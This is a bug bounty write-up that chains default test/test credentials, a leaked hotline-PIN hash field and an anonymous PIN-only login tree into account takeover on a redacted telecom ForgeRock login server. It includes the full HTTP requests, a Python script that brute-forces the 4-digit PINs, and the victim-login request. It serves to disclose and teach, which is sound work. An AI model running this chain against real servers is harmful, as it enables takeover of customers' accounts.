# From test/test to Account Takeover

- **Source URL:** https://medium.com/@silentcipher420/from-test-test-to-account-takeover-chaining-three-bugs-in-a-telecom-login-server-ba4757df6851
- **Fetched from:** https://medium.com/feed/@silentcipher420
- **Fetched:** 2026-12-23
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15057 (id 15057)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
I was testing a private Bug Bounty Program earlier. I will be redacting the target name, also been a long time since I wrote a writeup. Since the actual report was hell of a mess I used AI to help me write this article but my intention was to deliver the actual finding and knowledge behind it. So please cope up with that I promise the read will worth it.

This is a story of how three separate bugs on one login server added up to a full takeover of any customer’s account. I did not need an account of my own, the victim’s password, or any action from the victim.

The target is a large mobile telecom group that runs several consumer and business brands. All of those brands share one login server. I’ll call it login.\[REDACTED\].com, and I'll refer to the brands as brand-a, brand-b, brand-c and brand-d.

What Are The Three Bugs At Initial:

1. **Default credentials.** The login server still accepted the username test and password test. That gave me a valid session.
2. **Hash leak.** With that session I could list customers. The response included each customer’s ID and a hash of their 4-digit hotline PIN.
3. **PIN-only login.** A public login flow let anyone sign in as a customer with just their customer ID and that hotline PIN.

A 4-digit PIN has only 10,000 possible values, so cracking the hash took seconds. Customer ID + cracked PIN = logged in as the victim. 💥💥

### Some background first

You need a few terms to follow the rest of this post.

**ForgeRock Access Management (AM)**, formerly called OpenAM, is login a software that many large companies run. It handles sign-in, sessions and user data for their websites and apps.

**Realms.** AM can host several separate user groups on one server. Each group is called a realm. Here every brand had its own realm, for example /brand-a and /brand-b.

**Session token.** When you log in, AM gives you a token (here sent in a cookie called ciamsessionid). Anyone who holds that token is treated as logged in.

**Authentication modules and trees (journeys).** AM can log people in in different ways. A *module* is one login method, such as username and password. A *tree* (also called a *journey*) is a series of login steps chained together, for example password then SMS code. You start one by POSTing to /json/authenticate and naming the module or tree.

**Hotline PIN (PKK).** Many telecom customers choose a short PIN when they sign their contract. Support staff on the phone hotline ask for it to confirm who you are. On this platform it is stored in a user attribute called PKK.

**Argon2id.** A modern, slow password-hashing algorithm. “Slow” is the point: it makes guessing expensive. But if the secret only has 10,000 possible values, even a slow hash can be brute-forced quickly.

### Bug 1: Default credentials (test / test)

AM ships with a legacy login module called DataStore. On this server it still accepted the default test account. One unauthenticated request was enough to get a valid session.

**What we are doing:** We send a normal login request, but instead of a real customer’s username and password we use test / test. AM’s REST API reads the username and password from the X-OpenAM-Username and X-OpenAM-Password headers. The authIndexType=module&authIndexValue=DataStore part of the URL tells AM which login method to use. The body is just {} because the credentials are already in the headers.

**Request**

POST /signin/json/authenticate?realm=%2Fbrand-a&authIndexType=module&authIndexValue=DataStore HTTP/2

Host: login.\[REDACTED\].com

Content-Type: application/json

Accept-API-Version: resource=2.0, protocol=1.0

X-OpenAM-Username: test

X-OpenAM-Password: test

Content-Length: 2

{}

**Response**

HTTP/2 200 OK

Date: Sat, 05 Dec 2026 21:48:59 GMT

Content-Type: application/json

Content-Length: 190

Set-Cookie: amlbcookie=04; Path=/; Secure; HttpOnly; SameSite=none

Set-Cookie: ciamsessionid=R\_Q3ohnFj5Jzk75Nc10ftMfG5Ug.\*AAJTSQACMDMAAlNLABxGd3YranR2Q3ViaS8wd3JwM3QyalBOZkIwNGM9AAR0eXBlAANDVFMAAlMxAAIwNA..\*; Path=/; Secure; HttpOnly; SameSite=none

{"tokenId":"R\_Q3ohnFj5Jzk75Nc10ftMfG5Ug.\*AAJTSQACMDMAAlNLABxGd3YranR2Q3ViaS8wd3JwM3QyalBOZkIwNGM9AAR0eXBlAANDVFMAAlMxAAIwNA..\*","successUrl":"https://www.\[REDACTED\]/","realm":"/brand-a"}

The tokenId is a real session. I saved it as $TOKEN.

**Reading the response:** A 200 OK with a tokenId means the login worked. The same token is also set as the ciamsessionid cookie. The amlbcookie is only a load-balancer cookie that tells the server which backend node to use, so we can ignore it. From now on, sending this token with a request makes AM treat us as the logged-in test user.

Notice that this session belongs to the /brand-a realm. The account I took over later lives in a different brand's realm, /brand-b. So the chain crosses from one brand into another.

### Bug 2: The hotline PIN hash is readable

AM has a REST endpoint for reading users: /json/realms/root/realms/{realm}/users. Adding \_queryId=\* asks for all users, and \_fields picks which attributes come back.

With the test session I asked the brand-b realm for each user's ID, PKK and pKKLength.

**What we are doing:** We call the users endpoint and pass our session token in the ciamsessionid header, so AM knows who is asking. In the URL, \_queryId=\* means “all users”, \_pageSize=3 means “only give me 3 for now”, and \_fields=uid,PKK,pKKLength asks for just those three attributes. The Accept-API-Version header picks the API version this endpoint expects.

**Request**

GET /signin/json/realms/root/realms/brand-b/users?\_queryId=\*&\_pageSize=3&\_fields=uid,PKK,pKKLength HTTP/2

Host: login.\[REDACTED\].com

Accept-API-Version: resource=4.0, protocol=2.1

ciamsessionid: R\_Q3ohnFj5XXXXX10ftMfG5Ug.\*AAJTSQACMDMAAlNLABxGd3YranR2Q3ViaS8wd3JwM3QyalBOZkIwNGMXXXXXXXXFMAAlMxAAIwNA..\*

**Response** (customer IDs, salts and hashes masked)

HTTP/2 200 OK

Date: Sat, 05 Dec 2026 21:49:08 GMT

Content-Type: application/json;charset=UTF-8

Content-Length: 552

{"result":\[

{"\_id":"A-XXXX","\_rev":"-1","uid":\["A-XXXX"\]},

{"\_id":"A-XXXXX1","\_rev":"-1","uid":\["A-XXXXX1"\],

"PKK":\["m=32768,t=3,p=4$\<salt\_1>$\<hash\_1>"\],"pKKLength":\["4"\]},

{"\_id":"A-XXXXX2","\_rev":"-1","uid":\["A-XXXXX2"\],

"PKK":\["m=32768,t=3,p=4$\<salt\_2>$\<hash\_2>"\],"pKKLength":\["4"\]}

\],

"resultCount":3,"pagedResultsCookie":null,"totalPagedResultsPolicy":"NONE",

"totalPagedResults":-1,"remainingPagedResults":997}

Three problems in one response:

- **PKK** is the Argon2id hash of the customer's hotline PIN. It should never leave the server.
- **pKKLength** tells me how many digits the PIN has. Here it is 4, which shrinks the search space to exactly 10,000 values.
- **uid** is the customer ID. This is the username I need later, so I don't have to guess any usernames.

The server did hide userPassword and kbaInfo (security questions) from this endpoint. Someone had thought about sensitive fields, but PKK was missed.

remainingPagedResults: 997 shows the query is not limited to these three rows. By changing \_pageSize I could walk through the whole realm. In a sample of 100 records, 53 had a PKK and 48 of those had a 4-digit PIN.

The same query worked against the brand-b, brand-c and brand-d realms.

### Cracking the PIN offline

The PKK value is a standard Argon2 hash string with the $argon2id$v=19$ prefix removed. Its format is:

\<parameters>$\<base64 salt>$\<base64 hash>

A hash is one-way: you cannot turn it back into the PIN directly. What you can do is hash a guess and compare. The three parts above give us everything needed for that:

- **Parameters** (m=32768,t=3,p=4): how much memory (in KB), how many passes, and how many threads Argon2 used. We must use the same values.
- **Salt**: a random value mixed into the PIN before hashing, so two customers with the same PIN get different hashes. It is stored next to the hash, so we have it.
- **Hash**: the result we are trying to match.

To crack it, you hash every value from 0000 to 9999 with the same salt and parameters and check which one matches. Here is the script (pip install argon2-cffi):

import base64, sys, time

from argon2.low\_level import hash\_secret\_raw, Type

params, salt\_b64, hash\_b64 = sys.argv\[1\].split('$')

p = dict(kv.split('=') for kv in params.split(','))

salt = base64.b64decode(salt\_b64)

want = base64.b64decode(hash\_b64)

t0 = time.time()

for n in range(10000):

cand = '%04d' % n

if hash\_secret\_raw(cand.encode(), salt, int(p\['t'\]), int(p\['m'\]), int(p\['p'\]), len(want), Type.ID) == want:

print('PIN', cand, '(%.1f s)' % (time.time() - t0))

break

**How the script works:** It splits the PKK string on $ into parameters, salt and hash, and decodes the salt and hash from base64 into raw bytes. Then it loops from 0 to 9999, turns each number into a 4-digit string (7 becomes 0007), hashes it with Argon2id using the same salt and parameters, and compares the result to the stolen hash. When they match, it prints the PIN and how long it took.

Running it against the first hash:

$ python3 crack.py 'm=32768,t=3,p=4$\<salt\_1>$\<hash\_1>'

PIN \*\*\*\* (2.9 s)

With these parameters (m=32768, t=3, p=4) one guess takes about 30 ms on a single CPU core. Trying all 10,000 PINs takes about 300 seconds in the worst case. This one was found in 2.9 seconds. I cracked the second customer's PIN the same way.

Argon2id is a good choice of algorithm. It simply cannot protect a 4-digit secret once the hash is public.

### Bug 3: A login flow that only asks for the PIN

A cracked PIN is only useful if it can be used somewhere. In the same brand-b realm there was an authentication tree called ValidatePKK. It was reachable without logging in.

**How AM login flows work over the API:** You start a tree by POSTing an empty body {}. AM answers with an authId (a token that remembers where you are in the flow) and a list of callbacks. Each callback is a question the flow wants answered, such as a username or a code. You fill in the input values and POST everything back, together with the same authId. If the answers are right and there are no more steps, AM returns a session token.

**What we are doing:** We start the ValidatePKK tree to see what it asks for.

**Request**

POST /signin/json/realms/root/realms/brand-b/authenticate?authIndexType=service&authIndexValue=ValidatePKK HTTP/2

Host: login.\[REDACTED\].com

Content-Type: application/json

Accept-API-Version: resource=2.0, protocol=1.0

Content-Length: 2

{}

**Response**

HTTP/2 200 OK

Content-Type: application/json

{"authId":"\<authId>","callbacks":\[

{"type":"NameCallback","output":\[{"name":"prompt","value":"UID"}\],"input":\[{"name":"IDToken1","value":""}\]},

{"type":"NameCallback","output":\[{"name":"prompt","value":"HotLine Pin"}\],"input":\[{"name":"IDToken2","value":""}\]}

\]}

The flow asks for exactly two things: UID and HotLine Pin. There is no password, no one-time code, no email step and no lockout. Since bug 2 already handed out the UID, the PIN is the only real factor.

### Putting it together: logging in as the victim

I sent the victim’s customer ID and the cracked PIN back to the same flow.

**What we are doing:** We copy the authId from the previous response and send back the same two callbacks. This time IDToken1 (the UID field) holds the victim’s customer ID from bug 2, and IDToken2 (the HotLine Pin field) holds the PIN we cracked.

**Request**

POST /signin/json/realms/root/realms/brand-b/authenticate?authIndexType=service&authIndexValue=ValidatePKK HTTP/2

Host: login.\[REDACTED\].com

Content-Type: application/json

Accept-API-Version: resource=2.0, protocol=1.0

{"authId":"\<authId from the previous step>","callbacks":\[

{"type":"NameCallback","output":\[{"name":"prompt","value":"UID"}\],"input":\[{"name":"IDToken1","value":"A-XXXXX1"}\]},

{"type":"NameCallback","output":\[{"name":"prompt","value":"HotLine Pin"}\],"input":\[{"name":"IDToken2","value":"\*\*\*\*"}\]}

\]}

**Response**

HTTP/2 200 OK

Content-Type: application/json

Content-Length: 194

{"tokenId":"lzQF6Ns2QJsqTWCi7IpecVxbtnE.\*AAJTSQACMDMAAlNLABxvQ3cyU3JIL3dxVEhtOVR1clRIcjdCQzRqd009AAR0eXBlAANDVFMAAlMxAAIwMQ..\*","successUrl":"https://www.\[REDACTED\]/","realm":"/brand-b"}

That tokenId is a full login session for the victim. It is the same kind of token the brand's customer portal uses, and successUrl points to that portal.

To confirm the PIN was what unlocked the account, I sent the same request with 0000 and with 1234. Both returned HTTP 401 with Login failure. Only the cracked PIN worked. I reproduced the takeover three times.

### Cleanup

After each test, I logged the session out right away and did nothing inside the account.

Calling the sessions endpoint with \_action=logout and the token in the ciamsessionid header ends that session on the server, so the token stops working. This is good practice in bug bounty work: prove the impact, then remove anything you created.

curl -s -X POST \

'https://login.\[REDACTED\].com/signin/json/realms/root/realms/brand-b/sessions/?\_action=logout' \

-H 'ciamsessionid: lzQF6Ns2QJsqTWCi7IpecVxbtnE.\*AAJTSQACMDMAAlNLABxvQ3cyU3JIL3dxVEhtOVR1clRIcjdCQzRqd009AAR0eXBlAANDVFMAAlMxAAIwMQ..\*'

`{"result":"Successfully logged out"}`
### The full chain in a glance

1. POST /json/authenticate with test / test → session token.
2. GET /json/realms/root/realms/brand-b/users?\_queryId=\* with that token → customer IDs + PIN hashes + PIN length.
3. Brute-force the 4-digit PIN offline → plaintext PIN in seconds to minutes.
4. POST the customer ID and PIN to the anonymous ValidatePKK tree → victim's session.

What the attacker needs: nothing. No account, no prior knowledge of any victim, and one CPU core.

Now, I going to tell you something that might blow the shit out of you. It wasn’t a manual finding at all, my AI Agent found it 🤫

### Takeaways

None of these bugs needed advanced techniques. A forgotten default account, one field missing from a deny list, and a convenience login flow were enough.

When you test a login server, take every small finding and ask what else it lets you reach. Three medium-looking issues can add up to one critical one.

Thanks for reading!

HAPPY HACKING! :)
